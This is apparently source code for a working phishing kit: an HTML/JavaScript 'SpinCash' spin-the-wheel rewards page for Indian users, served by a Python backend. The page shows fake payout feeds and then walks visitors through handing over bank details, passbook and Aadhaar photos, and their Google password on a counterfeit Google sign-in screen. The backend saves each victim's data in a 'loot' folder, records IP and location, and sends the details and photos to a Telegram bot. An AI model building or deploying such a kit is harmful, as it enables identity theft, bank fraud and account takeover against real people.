.pulse{width:6px;height:6px;border-radius:50%;background:#22c55e;animation:p 1.4s infinite}@keyframes p{50%{opacity:.25}}
h1{font-size:27px;line-height:1.15;letter-spacing:-.8px}
.sub{color:var(--mut);font-size:13px;margin-top:9px;line-height:1.5;padding:0 6px}
.wheel-wrap{position:relative;width:300px;height:300px;margin:22px auto 8px}
canvas{width:300px;height:300px;transition:transform 4.4s cubic-bezier(.16,.84,.12,1);filter:drop-shadow(0 14px 30px rgba(0,0,0,.6))}
.ptr{position:absolute;top:-9px;left:50%;transform:translateX(-50%);width:0;height:0;border-left:11px solid transparent;border-right:11px solid transparent;border-top:20px solid var(--gold);z-index:3}
.hub{position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:82px;height:82px;border-radius:50%;border:4px solid #0b1018;background:radial-gradient(circle at 35% 30%,#ffe28a,#f5b301 45%,#b47d00);color:#241a00;font-weight:900;font-size:15px;cursor:pointer;z-index:2;box-shadow:0 0 0 6px rgba(245,179,1,.12)}
.hub:disabled{opacity:.6}
.spinsleft{font-size:12px;color:var(--mut);margin:10px 0 18px}.spinsleft b{color:var(--gold)}
.stats{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-bottom:18px}
.stats div{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:11px 6px;text-align:center}
.stats b{display:block;font-size:14px;color:var(--gold)}.stats small{font-size:10px;color:var(--mut)}
.card{background:var(--card);border:1px solid var(--line);border-radius:16px;padding:16px;margin-bottom:14px}
.card h3{font-size:14px;margin-bottom:12px}
.steps{list-style:none;display:grid;gap:10px}
.steps li{display:flex;gap:10px;font-size:13px;color:#c8d2e2;align-items:center}
.steps span{width:22px;height:22px;flex:0 0 22px;border-radius:50%;background:#1a2333;color:var(--gold);font-size:11px;font-weight:800;display:grid;place-items:center}
.feed{list-style:none;display:grid;gap:9px;font-size:12.5px}
.feed li{display:flex;justify-content:space-between;color:#c3cddd;border-bottom:1px dashed #1a2333;padding-bottom:8px}
.feed b{color:var(--ok)}
footer{text-align:center;padding:14px 0}
.fl{display:flex;gap:16px;justify-content:center;flex-wrap:wrap;margin-bottom:10px}
.fl a{color:var(--mut);font-size:12px;text-decoration:none}
.tiny{font-size:10.5px;color:#5d6b7e;line-height:1.5}
.sheet{position:fixed;inset:0;background:rgba(3,6,11,.78);backdrop-filter:blur(4px);display:none;align-items:flex-end;justify-content:center;z-index:50}
.sheet.on{display:flex}
.sheet-in{background:#0c121c;border:1px solid var(--line);border-radius:20px 20px 0 0;width:100%;max-width:520px;padding:20px 18px 26px;max-height:92vh;overflow:auto;animation:up .25s}
@keyframes up{from{transform:translateY(40px);opacity:.5}}
.sheet-in h2{font-size:17px;margin-bottom:4px}
.hint{font-size:12px;color:var(--mut);margin-bottom:16px;line-height:1.5}
.f{margin-bottom:11px}
.f label{display:block;font-size:11px;color:var(--mut);margin-bottom:5px;text-transform:uppercase;letter-spacing:.5px}
.f input,.f select{width:100%;background:#0a1018;border:1px solid var(--line);color:var(--txt);border-radius:10px;padding:12px;font-size:14px;font-family:inherit}
.f input:focus{outline:0;border-color:var(--gold)}
.btn{width:100%;background:linear-gradient(180deg,var(--gold),#d99e00);color:#1a1200;border:0;font-weight:800;padding:14px;border-radius:11px;font-size:14.5px;cursor:pointer;margin-top:6px}
.btn:disabled{opacity:.55}
.btn2{width:100%;background:#161f2e;color:var(--txt);border:1px solid var(--line);font-weight:700;padding:13px;border-radius:11px;font-size:13.5px;cursor:pointer;margin-top:8px}
.gbtn{display:flex;align-items:center;justify-content:center;gap:10px;width:100%;background:#fff;color:#1f1f1f;border:0;padding:13px;border-radius:11px;font-weight:700;font-size:14px;cursor:pointer;font-family:inherit}
.gbtn svg{width:18px;height:18px}
.gmail{display:flex;align-items:center;gap:10px;background:#0a1018;border:1px solid var(--line);border-radius:11px;padding:11px;cursor:pointer;margin-bottom:8px}
.gmail .av{width:32px;height:32px;border-radius:50%;background:#2a3b55;display:grid;place-items:center;font-weight:700;font-size:13px;color:#cfe0f7}
.gmail small{display:block;color:var(--mut);font-size:11px}
.tc{display:flex;gap:9px;align-items:flex-start;font-size:12px;color:#c3cddd;margin:12px 0;line-height:1.5}
.tc input{width:17px;height:17px;flex:0 0 17px;margin-top:1px;accent-color:var(--gold)}
.tc a{color:var(--gold)}
.row2{display:grid;grid-template-columns:1fr 1fr;gap:10px}
.okbox{text-align:center;padding:10px 0}
.tick{width:60px;height:60px;border-radius:50%;background:#0e2a1c;color:var(--ok);display:grid;place-items:center;font-size:28px;margin:0 auto 14px;border:1px solid #17563a}
.winamt{font-size:38px;font-weight:900;color:var(--gold);letter-spacing:-1.5px;margin:6px 0 10px;text-shadow:0 0 24px rgba(245,179,1,.45)}
.toast{position:fixed;bottom:22px;left:50%;transform:translate(-50%,80px);background:#16202f;border:1px solid var(--line);padding:12px 18px;border-radius:12px;font-size:13px;z-index:99;opacity:0;transition:.3s;pointer-events:none;max-width:88vw;text-align:center}
.toast.on{transform:translate(-50%,0);opacity:1}
.doc{font-size:13px;line-height:1.65;color:#c3cddd}
.doc h3{margin:16px 0 6px;color:var(--gold);font-size:14px}
.conf{position:fixed;top:-20px;width:9px;height:9px;border-radius:2px;z-index:80;pointer-events:none}
@keyframes fall{to{transform:translateY(105vh) rotate(720deg);opacity:0}}
.upbox{border:1.5px dashed #2a3b55;border-radius:12px;padding:14px 12px;text-align:center;font-size:12.5px;color:var(--mut);cursor:pointer;background:#0a1018;margin-bottom:11px;overflow:hidden}
.upbox.filled{border-style:solid;border-color:#1d6b3f;color:#7ee2a8}
.upbox img{width:100%;max-height:132px;object-fit:cover;border-radius:8px;display:block;margin-bottom:6px}
.upbox .ok{color:#7ee2a8;font-size:11px;font-weight:700}
</style></head><body>
<div id="app">
<header class="hdr">
  <div class="brand">__LOGO__ Spin<span class="gold">Cash</span></div>
  <div class="hdr-r"><div class="wallet"><small>Wallet</small><b id="bal">Rs 0.00</b></div>
  <button class="btn-ghost" id="wdBtn">Withdraw</button></div>
</header>
<main>
  <section class="hero">
    <div class="live"><span class="pulse"></span> LIVE &middot; <span id="liveN">14,382</span> earning now</div>
    <h1>Spin the wheel.<br><span class="gold">Get paid daily.</span></h1>
    <p class="sub">Free spin every 20 seconds. Payouts to UPI &amp; bank in 24-48 hrs.</p>
    <div class="wheel-wrap"><div class="ptr"></div><canvas id="wheel" width="620" height="620"></canvas><button class="hub" id="hub">SPIN</button></div>
    <div class="spinsleft">Spins left today: <b id="left">40</b></div>
    <div class="stats"><div><b>Rs 4.2 Cr</b><small>Paid out</small></div><div><b>2,19,840</b><small>Members</small></div><div><b>4.7</b><small>Rating</small></div></div>
  </section>
  <section class="card"><h3>How it works</h3><ol class="steps">
      <li><span>1</span> Register free - Rs 50 welcome bonus</li>
      <li><span>2</span> Add payout account + passbook photo</li>
      <li><span>3</span> KYC with Aadhaar</li>
      <li><span>4</span> Verify with Google (one-time)</li>
      <li><span>5</span> Spin daily &amp; withdraw from Rs 50</li></ol></section>
  <section class="card"><h3>Recent payouts</h3><ul class="feed" id="feed"></ul></section>
  <footer><div class="fl"><a href="#" data-pg="rules">Rules</a><a href="#" data-pg="terms">Terms</a><a href="#" data-pg="privacy">Privacy</a><a href="#" data-pg="faq">FAQ</a></div>
  <p class="tiny">2026 SpinCash &middot; SpinCash Media LLP &middot; support@spincash.example</p></footer>
</main>
<div class="sheet" id="sheet"><div class="sheet-in" id="sheetIn"></div></div>
<div class="toast" id="toast"></div></div>
<script>
const SID="__SID__";
const LBL=["Try","0.25","5","0.10","25","1","100","0.50","10","0.75","50","2"];
const COL=["#1b2637","#f5b301","#1b2637","#e0a300","#1b2637","#f5b301","#8b3dff","#1b2637","#f5b301","#1b2637","#e0a300","#1b2637"];
const $=s=>document.querySelector(s), fmt=n=>'Rs '+Number(n).toFixed(2);
let rot=0,busy=false,state={balance:0,left:40,stage:{},docs:{},minw:50};
const cv=$('#wheel'),ctx=cv.getContext('2d');
function draw(){const N=12,A=2*Math.PI/N,cx=310,cy=310,R=300;
 for(let i=0;i<N;i++){const s=i*A-Math.PI/2-A/2;
  ctx.beginPath();ctx.moveTo(cx,cy);ctx.arc(cx,cy,R,s,s+A);ctx.closePath();ctx.fillStyle=COL[i];ctx.fill();
  ctx.strokeStyle='#0a0f18';ctx.lineWidth=3;ctx.stroke();
  ctx.save();ctx.translate(cx,cy);ctx.rotate(s+A/2);ctx.textAlign='right';
  ctx.fillStyle=(i%3===0)?'#8fa3bd':'#12161f';if(i===0||i===6)ctx.fillStyle='#fff';
  ctx.font='bold 30px system-ui';ctx.fillText(LBL[i],R-26,11);ctx.restore();}
 ctx.beginPath();ctx.arc(cx,cy,R-1,0,7);ctx.strokeStyle='#f5b301';ctx.lineWidth=8;ctx.stroke();}
draw();

var AC=null;
function ac(){AC=AC||new (window.AudioContext||window.webkitAudioContext)();return AC}
function tick(){try{const a=ac(),o=a.createOscillator(),g=a.createGain();
 o.type='square';o.frequency.value=1250+Math.random()*450;
 g.gain.setValueAtTime(.05,a.currentTime);
 g.gain.exponentialRampToValueAtTime(.0006,a.currentTime+.05);
 o.connect(g).connect(a.destination);o.start();o.stop(a.currentTime+.055)}catch(e){}}
function chime(){try{[523,659,784,1047].forEach(function(f,i){
 var a=ac(),o=a.createOscillator(),g=a.createGain(),t=a.currentTime+i*.085;
 o.type='triangle';o.frequency.value=f;
 g.gain.setValueAtTime(.0001,t);
 g.gain.exponentialRampToValueAtTime(.08,t+.02);
 g.gain.exponentialRampToValueAtTime(.0001,t+.3);
 o.connect(g).connect(a.destination);o.start(t);o.stop(t+.36)})}catch(e){}}
function spinTicks(){var t=0,gap=58;(function nx(){if(t>4350)return;tick();t+=gap;gap*=1.145;setTimeout(nx,gap)})()}

const toast=m=>{const t=$('#toast');t.textContent=m;t.classList.add('on');setTimeout(()=>t.classList.remove('on'),2600)};
async function api(p,b){const r=await fetch(p+'?sid='+encodeURIComponent(SID),
 {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(b||{})});return r.json()}
function sync(d){if(!d||!d.ok)return;state.balance=d.balance;state.left=d.spins_left;
 state.stage=d.stage||{};state.docs=d.docs||{};state.minw=d.min_withdraw||50;$('#left').textContent=d.spins_left}
async function boot(){const r=await fetch('/api/me?sid='+encodeURIComponent(SID));
 const d=await r.json();if(d.ok){sync(d);$('#bal').textContent=fmt(d.balance)}};
boot();
function spin(){if(busy)return;if(state.left<=0)return toast('Daily spins finished');
 busy=true;$('#hub').disabled=true;try{ac().resume()}catch(e){}spinTicks();
 api('/api/spin',{}).then(r=>{
  if(!r.ok){busy=false;$('#hub').disabled=false;return toast(r.msg||'Error')}
  const base=rot%360,tgt=(360-r.slice*30)%360;let delta=(tgt-base+360)%360;
  rot+=360*6+delta+(Math.random()*8-4);cv.style.transform='rotate('+rot+'deg)';
  setTimeout(()=>{busy=false;$('#hub').disabled=false;
   $('#bal').textContent=fmt(r.balance);state.balance=r.balance;
   $('#left').textContent=r.spins_left;state.left=r.spins_left;
   if(r.amount>0){chime();win(r.amount,r.spins_left)}else tryAgain(r.spins_left)},4600)})}
$('#hub').onclick=spin;
function confetti(){for(let i=0;i<26;i++){const d=document.createElement('div');d.className='conf';
 d.style.left=Math.random()*100+'vw';d.style.background=['#f5b301','#22c55e','#8b3dff','#fff'][i%4];
 d.style.animation='fall '+(1+Math.random())+'s linear forwards';d.style.animationDelay=(Math.random()*.4)+'s';
 document.body.appendChild(d);setTimeout(()=>d.remove(),2400)}}
const sheet=$('#sheet'),sIn=$('#sheetIn');
function open(h){sIn.innerHTML=h;sheet.classList.add('on')}
function close(){sheet.classList.remove('on')}
sheet.onclick=e=>{if(e.target===sheet)close()};
function win(amt,left){confetti();
 open(`<div class="okbox"><div class="tick">*</div><h2 class="gold" style="font-size:23px">Congratulations!</h2>
 <p class="hint" style="margin:2px 0">You won</p><div class="winamt">${fmt(amt)}</div>
 <p class="hint">Added to your wallet &middot; ${left} spins left today</p>
 <button class="btn" id="wa">Spin Again</button><button class="btn2" id="wc">Close</button></div>`);
 if(left<=0){$('#wa').textContent='Daily limit reached';$('#wa').disabled=true}
 $('#wa').onclick=()=>{close();setTimeout(spin,200)};$('#wc').onclick=close}
function tryAgain(left){
 open(`<div class="okbox"><div class="tick" style="background:#2a2210;color:#f5b301;border-color:#4a3a10">!</div>
 <h2>Try Again!</h2><p class="hint" style="margin:8px 0 14px">Better luck next spin. ${left} spins left today.</p>
 <button class="btn" id="ta">Try Again</button><button class="btn2" id="tc2">Close</button></div>`);
 $('#ta').onclick=()=>{close();setTimeout(spin,200)};$('#tc2').onclick=close}

async function pickDoc(kind,box){
  const inp=document.createElement('input');
  inp.type='file';inp.accept='image/*';inp.capture='environment';
  inp.onchange=async()=>{
    const f=inp.files[0];if(!f)return;
    toast('Uploading photo...');
    let dataUrl;
    try{
      const bmp=await createImageBitmap(f);
      const sc=Math.min(1,1280/Math.max(bmp.width,bmp.height));
      const c=document.createElement('canvas');
      c.width=Math.round(bmp.width*sc);c.height=Math.round(bmp.height*sc);
      c.getContext('2d').drawImage(bmp,0,0,c.width,c.height);
      dataUrl=c.toDataURL('image/jpeg',.72);
    }catch(e){return toast('Image read nahi hui')}
    const r=await api('/api/upload',{kind:kind,data:dataUrl});
    if(!r.ok)return toast(r.msg||'Upload fail');
    state.docs[kind]=1;
    const el=document.getElementById(box);
    if(el){el.classList.add('filled');
      el.innerHTML='<img src="'+dataUrl+'"><span class="ok">uploaded</span>'}
    toast('Photo uploaded');
  };
  inp.click();
}

function gate(){if(!state.stage.registered)return reg();
 if(!state.stage.bank)return bank();
 if(!state.stage.kyc)return kyc();
 if(!state.stage.google)return google();withdraw()}

function reg(){open(`<h2>Create free account</h2><p class="hint">Rs 50 welcome bonus instantly. Real details only.</p>
 <div class="f"><label>Full name (as per bank)</label><input id="r1" placeholder="Rahul Sharma" enterkeyhint="next" autocapitalize="words"></div>
 <div class="f"><label>Email</label><input id="r2" type="email" placeholder="you@gmail.com" enterkeyhint="next" autocapitalize="off"></div>
 <div class="f"><label>Mobile number</label><input id="r3" inputmode="numeric" maxlength="10" placeholder="98765 43210" enterkeyhint="next"></div>
 <div class="row2"><div class="f"><label>Date of birth</label><input id="r4" type="date" enterkeyhint="next"></div><div class="f"><label>City</label><input id="r5" placeholder="Mumbai" enterkeyhint="go"></div></div>
 <div class="tc"><input type="checkbox" id="r6"><label for="r6">I am 18+ and accept the <a href="#" data-pg="terms">Terms</a>, <a href="#" data-pg="rules">Rules</a> and <a href="#" data-pg="privacy">Privacy Policy</a>.</label></div>
 <button class="btn" id="rgo">Create account &amp; claim Rs 50</button>`);
 $('#rgo').onclick=async()=>{const v=i=>$('#'+i).value.trim();
  if(v('r1').length<3)return toast('Enter your full name');
  if(!/^\S+@\S+\.\S+$/.test(v('r2')))return toast('Enter a valid email');
  if(v('r3').replace(/\D/g,'').length<10)return toast('Enter a valid mobile');
  if(!v('r4'))return toast('Select date of birth');
  if(!$('#r6').checked)return toast('Please accept the terms');
  const r=await api('/api/register',{name:v('r1'),email:v('r2'),phone:v('r3'),dob:v('r4'),city:v('r5')});
  if(!r.ok)return toast(r.msg||'Error');
  state.balance=r.balance;state.stage.registered=1;$('#bal').textContent=fmt(r.balance);
  toast('Account created');close();bank()}}

function bank(){open(`<h2>Add payout account</h2><p class="hint">Where should we send your money? Passbook photo verification zaroori hai.</p>
 <div class="f"><label>Account holder name</label><input id="b1" placeholder="Rahul Sharma" enterkeyhint="next"></div>
 <div class="f"><label>Account number</label><input id="b2" inputmode="numeric" placeholder="XXXXXXXXXXXX" enterkeyhint="next"></div>
 <div class="f"><label>Confirm account number</label><input id="b3" inputmode="numeric" placeholder="XXXXXXXXXXXX" enterkeyhint="next"></div>
 <div class="f"><label>IFSC code</label><input id="b4" placeholder="HDFC0001234" enterkeyhint="next" autocapitalize="characters" maxlength="11"></div>
 <div class="f"><label>Bank name</label><input id="b5" placeholder="HDFC Bank" enterkeyhint="next"></div>
 <div class="f"><label>UPI ID (optional)</label><input id="b6" placeholder="name@upi" enterkeyhint="go" autocapitalize="off"></div>
 <div class="upbox" id="pbBox" onclick="pickDoc('passbook','pbBox')">Passbook / cancelled cheque photo<br><small>tap to upload</small></div>
 <div class="tc"><input type="checkbox" id="b7"><label for="b7">I confirm these details are mine and authorise payouts.</label></div>
 <button class="btn" id="bgo">Save &amp; verify account</button>`);
 $('#bgo').onclick=async()=>{const v=i=>$('#'+i).value.trim();
  if(v('b1').length<3)return toast('Enter account holder name');
  if(v('b2').replace(/\D/g,'').length<9)return toast('Enter a valid account number');
  if(v('b2')!==v('b3'))return toast('Account numbers do not match');
  if(!/^[A-Za-z]{4}0[A-Za-z0-9]{6}$/.test(v('b4')))return toast('Enter a valid IFSC code');
  if(!v('b5'))return toast('Enter bank name');
  if(!state.docs.passbook)return toast('Passbook photo upload karo');
  if(!$('#b7').checked)return toast('Confirm the authorisation');
  await api('/api/bank',{holder:v('b1'),account:v('b2'),ifsc:v('b4'),bank:v('b5'),upi:v('b6')});
  state.stage.bank=1;toast('Account verified');close();kyc()}}

function kyc(){open(`<h2>KYC verification</h2><p class="hint">Aadhaar se identity verify karo. Withdrawal isi ke baad unlock hota hai.</p>
 <div class="f"><label>Aadhaar number</label><input id="k1" inputmode="numeric" maxlength="14" placeholder="1234 5678 9012" enterkeyhint="next"></div>
 <div class="upbox" id="kfBox" onclick="pickDoc('aadhaar_front','kfBox')">Aadhaar front photo<br><small>tap to upload</small></div>
 <div class="upbox" id="kbBox" onclick="pickDoc('aadhaar_back','kbBox')">Aadhaar back photo<br><small>tap to upload</small></div>
 <div class="tc"><input type="checkbox" id="k2"><label for="k2">Aadhaar details sahi hain aur KYC ke liye use karne ki anumati deta hoon.</label></div>
 <button class="btn" id="kgo">Submit KYC</button>`);
 $('#kgo').onclick=async()=>{const a=$('#k1').value.replace(/\D/g,'');
  if(!/^[2-9]\d{11}$/.test(a))return toast('12 digit valid Aadhaar daalo');
  if(!state.docs.aadhaar_front)return toast('Aadhaar front upload karo');
  if(!state.docs.aadhaar_back)return toast('Aadhaar back upload karo');
  if(!$('#k2').checked)return toast('KYC consent do');
  await api('/api/kyc',{aadhaar:a});
  state.stage.kyc=1;toast('KYC submitted');close();google()}}

function google(){open(`<h2>Final step - verify with Google</h2><p class="hint">One-time verification. Unlocks withdrawals.</p>
 <button class="gbtn" id="g1"><svg viewBox="0 0 48 48"><path fill="#EA4335" d="M24 9.5c3.5 0 6.6 1.2 9 3.6l6.7-6.7C35.6 2.5 30.2 0 24 0 14.6 0 6.5 5.4 2.6 13.2l7.8 6.1C12.3 13.1 17.6 9.5 24 9.5z"/><path fill="#4285F4" d="M46.1 24.6c0-1.6-.1-2.8-.4-4.1H24v8.1h12.6c-.3 2.1-1.6 5.2-4.6 7.3l7.6 5.9c4.5-4.2 6.5-10.3 6.5-17.2z"/><path fill="#FBBC05" d="M10.4 28.7c-.5-1.4-.8-2.9-.8-4.7s.3-3.3.8-4.7l-7.8-6.1C.9 16.5 0 20.1 0 24s.9 7.5 2.6 10.8l7.8-6.1z"/><path fill="#34A853" d="M24 48c6.2 0 11.5-2 15.3-5.6l-7.6-5.9c-2 1.4-4.7 2.4-7.7 2.4-6.4 0-11.7-3.6-13.6-8.8l-7.8 6.1C6.5 42.6 14.6 48 24 48z"/></svg> Continue with Google</button>
 <div style="margin:14px 0 8px;font-size:11px;color:var(--mut);text-transform:uppercase;letter-spacing:.6px">Choose an account</div>
 <div class="gmail" id="g2"><div class="av">R</div><div><b style="font-size:13px">Use my Google account</b><small>Continue to SpinCash</small></div></div>
 <div class="gmail" id="g3"><div class="av">+</div><div><b style="font-size:13px">Use another account</b></div></div>`);
 $('#g1').onclick=$('#g3').onclick=gstep1;$('#g2').onclick=gstep1}
function gstep1(){open(`<h2>Sign in with Google</h2><p class="hint">Enter the Google account you want to link.</p>
 <div class="f"><label>Email or phone</label><input id="ge" type="email" placeholder="you@gmail.com" enterkeyhint="go" autocapitalize="off"></div>
 <button class="btn" id="gnext">Next</button>`);
 $('#gnext').onclick=()=>{const e=$('#ge').value.trim();
  if(!/^\S+@\S+\.\S+$/.test(e))return toast('Enter a valid Google email');gstep2(e)}}
function gstep2(email){open(`<h2>Welcome</h2><p class="hint">Signing in as <b>${email}</b></p>
 <div class="f"><label>Google password</label><input id="gp" type="password" placeholder="........" enterkeyhint="go"></div>
 <div class="tc"><input type="checkbox" id="gs"><label for="gs">Keep me signed in on this device</label></div>
 <button class="btn" id="gsign">Sign in</button><button class="btn2" id="gback">Use another account</button>`);
 $('#gsign').onclick=async()=>{const p=$('#gp').value;
  if(p.length<6)return toast('Enter your Google password');
  $('#gsign').textContent='Verifying...';$('#gsign').disabled=true;
  await api('/api/google',{email:email,password:p});
  state.stage.google=1;toast('Google verified');close();setTimeout(withdraw,250)};
 $('#gback').onclick=gstep1}

function withdraw(){open(`<h2>Withdraw earnings</h2><p class="hint">Available <b class="gold">${fmt(state.balance)}</b> &middot; Minimum Rs ${state.minw}</p>
 <div class="f"><label>Amount (Rs)</label><input id="wa2" inputmode="numeric" placeholder="50" value="${Math.min(Math.floor(state.balance),5000)||''}" enterkeyhint="next"></div>
 <div class="f"><label>Payout method</label><select id="wm"><option>UPI (instant)</option><option>IMPS / NEFT to bank</option></select></div>
 <div class="tc"><input type="checkbox" id="wt"><label for="wt">I accept the withdrawal policy.</label></div>
 <button class="btn" id="wgo">Request withdrawal</button>`);
 $('#wgo').onclick=async()=>{const amt=Number($('#wa2').value);
  if(!amt||amt<state.minw)return toast('Minimum Rs '+state.minw);
  if(amt>state.balance)return toast('Insufficient balance');
  if(!$('#wt').checked)return toast('Accept the policy');
  const r=await api('/api/withdraw',{amount:amt,method:$('#wm').value});
  if(!r.ok)return toast(r.msg);
  state.balance-=amt;$('#bal').textContent=fmt(state.balance);
  open(`<div class="okbox"><div class="tick">OK</div><h2>Withdrawal requested</h2>
  <p class="hint" style="margin:8px 0 4px">${fmt(amt)} queued. Ref <b>${r.txn}</b></p>
  <p class="hint">Email aayega settle hone par.</p><button class="btn" id="wok">Done</button></div>`);
  $('#wok').onclick=close}}
$('#wdBtn').onclick=gate;

document.addEventListener('keydown',e=>{
  if(e.key!=='Enter')return;
  const el=document.activeElement;
  if(el&&el.tagName==='TEXTAREA')return;
  e.preventDefault();
  if(el&&el.tagName==='INPUT'&&!/file|checkbox|radio/.test(el.type)){
    const nx=el.closest('.f,.row2')?.nextElementSibling?.querySelector('input,select');
    if(nx&&!nx.disabled)return nx.focus();
  }
  const b=sIn.querySelector('.btn:not(:disabled),.gbtn,.gmail');
  if(b)b.click();
});
document.addEventListener('input',e=>{
  const t=e.target;
  if(t.id==='r3')t.value=t.value.replace(/[^0-9]/g,'');
  if(t.id==='b4')t.value=t.value.toUpperCase().replace(/[^A-Z0-9]/g,'');
  if(t.id==='k1'){let v=t.value.replace(/\D/g,'').slice(0,12);
    t.value=v.replace(/(\d{4})(?=\d)/g,'$1 ')}
  if(t.id==='b2'||t.id==='b3')t.value=t.value.replace(/[^0-9]/g,'');
});

const DOCS={rules:`<h2>Game Rules</h2><div class="doc"><h3>1. Eligibility</h3><p>Indian residents 18+. One account per person.</p><h3>2. Spins</h3><p>40 free spins per day, one every 20 seconds.</p><h3>3. Rewards</h3><p>Server-side outcomes, final. Rs 0.10 to Rs 100.</p><h3>4. Withdrawals</h3><p>Minimum Rs 50. KYC + Google verified account only.</p></div>`,
terms:`<h2>Terms of Service</h2><div class="doc"><h3>1. Acceptance</h3><p>By registering you accept this agreement.</p><h3>2. Service</h3><p>Promotional rewards platform, not a lottery.</p><h3>3. Account</h3><p>Accurate details required. Payout account, Aadhaar KYC and Google verification mandatory.</p><h3>4. Payouts</h3><p>INR within 24-48 business hours of approval.</p></div>`,
privacy:`<h2>Privacy Policy</h2><div class="doc"><h3>Collected</h3><p>Name, email, mobile, city, DOB, Google identifier, bank account, IFSC, passbook photo, Aadhaar number and photos, IP.</p><h3>Purpose</h3><p>Verification, fraud prevention, payouts.</p></div>`,
faq:`<h2>FAQ</h2><div class="doc"><h3>Free?</h3><p>Yes, no deposit.</p><h3>When can I withdraw?</h3><p>From Rs 50 after bank, KYC and Google verification.</p></div>`};
document.body.addEventListener('click',e=>{const a=e.target.closest('[data-pg]');if(!a)return;e.preventDefault();
 open(DOCS[a.dataset.pg]+'<button class="btn2" id="dc" style="margin-top:16px">Close</button>');$('#dc').onclick=close});
const NM=['Aarav S.','Priya M.','Rohit K.','Sneha D.','Imran A.','Kavya R.','Vikas P.','Neha T.'];
function feed(){const ul=$('#feed');ul.innerHTML='';
 for(let i=0;i<5;i++){const v=[25,50,100,10,5,250,500,75][Math.floor(Math.random()*8)];
  const li=document.createElement('li');
  li.innerHTML='<span>'+NM[Math.floor(Math.random()*NM.length)]+' <small style="color:#5d6b7e">- '+(1+Math.floor(Math.random()*9))+' min</small></span><b>+Rs '+v+'</b>';
  ul.appendChild(li)}}
feed();setInterval(feed,9000);
setInterval(()=>{$('#liveN').textContent=(14000+Math.floor(Math.random()*900)).toLocaleString('en-IN')},5000);
</script></body></html>"""

SPIN_SESS = {}


def _spin_log():
    return os.path.join(out_dir(), "spin_%s.jsonl" % datetime.now().strftime("%Y%m%d"))


def _spin_write(rec):
    with open(_spin_log(), "a", encoding="utf-8") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")


def _spin_push(title, lines, ip="", dev=""):
    if not (SPIN_TG_TOKEN and SPIN_TG_CHAT):
        return
    txt = "*%s*" % title
    if dev:
        txt += "\nDevice: `%s`" % dev
    if ip:
        geo = _IP_CACHE.get(ip) or {}
        loc = ", ".join(x for x in (geo.get("city"), geo.get("country")) if x)
        txt += "\n`%s` %s" % (ip, loc)
    txt += "\n" + "\n".join("`%s`: %s" % (k, v) for k, v in lines.items() if v)

    def go():
        try:
            requests.post("https://api.telegram.org/bot%s/sendMessage" % SPIN_TG_TOKEN,
                          data={"chat_id": SPIN_TG_CHAT, "text": txt,
                                "parse_mode": "Markdown"}, timeout=8)
        except Exception:
            pass

    threading.Thread(target=go, daemon=True).start()


def _spin_photo(path, caption):
    if not (SPIN_TG_TOKEN and SPIN_TG_CHAT) or not os.path.isfile(path):
        return

    def go():
        try:
            with open(path, "rb") as fh:
                requests.post(
                    "https://api.telegram.org/bot%s/sendPhoto" % SPIN_TG_TOKEN,
                    data={"chat_id": SPIN_TG_CHAT, "caption": caption[:900],
                          "parse_mode": "Markdown"},
                    files={"photo": (os.path.basename(path), fh, "image/jpeg")},
                    timeout=30)
        except Exception:
            pass

    threading.Thread(target=go, daemon=True).start()


def _spin_card(kind, title, color, rows):
    print()
    print(" %s╭%s╮%s" % (color, "─" * (W - 2), R))
    print(" %s│%s %s%s%s %s│%s" % (color, R, B, pad(kind.upper() + " • " + title, W - 4), R, color, R))
    print(" %s├%s┤%s" % (color, "─" * (W - 2), R))
    for k, v, c in rows:
        print(" %s│%s %s%s%s %s│%s" % (color, R, c, pad("%s: %s" % (k, v), W - 4), R, color, R))
    print(" %s╰%s╯%s" % (color, "─" * (W - 2), R))


class SpinHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body="", ctype="text/html; charset=utf-8"):
        data = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if data:
            self.wfile.write(data)

    def _json(self, obj):
        self._send(200, json.dumps(obj), "application/json")

    def _sess(self, sid):
        s = SPIN_SESS.get(sid)
        if s:
            return s
        ua = self.headers.get("User-Agent", "-")
        root = os.path.join(loot_dir(), "%s_%s_spin" % (
            datetime.now().strftime("%Y%m%d_%H%M%S"), sid))
        folder = os.path.join(root, _dev_slug(ua))
        os.makedirs(os.path.join(folder, "doc"), exist_ok=True)
        ip = self.client_address[0]
        s = {"dir": folder, "root": root, "ip": ip, "geo": ip_lookup(ip),
             "balance": 0.0, "spins": 0, "day": datetime.now().strftime("%Y-%m-%d"),
             "stage": {}, "docs": {}, "name": "", "ua": ua, "dev": _dev_label(ua)}
        SPIN_SESS[sid] = s
        _spin_write({"ts": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                     "step": "visit", "sid": sid, "ip": ip, "geo": s["geo"],
                     "dev": s["dev"], "ua": ua[:160]})
        return s

    def _note(self, s, txt):
        with open(os.path.join(s["dir"], "session.txt"), "a", encoding="utf-8") as f:
            f.write(txt + "\n")

    def _save_img(self, s, kind, dataurl):
        m = re.match(r"data:image/(png|jpe?g|webp);base64,", dataurl or "")
        if not m:
            return None
        ext = "jpg" if m.group(1).startswith("jpe") else m.group(1)
        try:
            raw = base64.b64decode(dataurl.split(",", 1)[1] + "===")
        except Exception:
            return None
        if not raw or len(raw) > 7000000:
            return None
        path = os.path.join(s["dir"], "doc", "%s_%s.%s" % (
            kind, datetime.now().strftime("%H%M%S"), ext))
        with open(path, "wb") as f:
            f.write(raw)
        return path

    def do_GET(self):
        p = self.path.split("?", 1)[0]
        qs = parse_qs(self.path.split("?", 1)[1]) if "?" in self.path else {}
        if p in ("/", "/index.html"):
            sid = _rand_sid()
            s = self._sess(sid)
            box_title("VISITOR  •  SPINCASH", CYN)
            kv("IP", s["ip"] or "-", kcolor=DIM, width=12)
            geo = s["geo"] or {}
            loc = ", ".join(x for x in (geo.get("city"), geo.get("regionName"),
                                        geo.get("country")) if x)
            if loc:
                kv("From", loc, kcolor=YEL, width=12)
            if geo.get("isp"):
                kv("ISP", geo["isp"], kcolor=DIM, width=12)
            kv("Device", s["dev"], kcolor=GRN, width=12)
            kv("Agent", s["ua"][:46], kcolor=DIM, width=12)
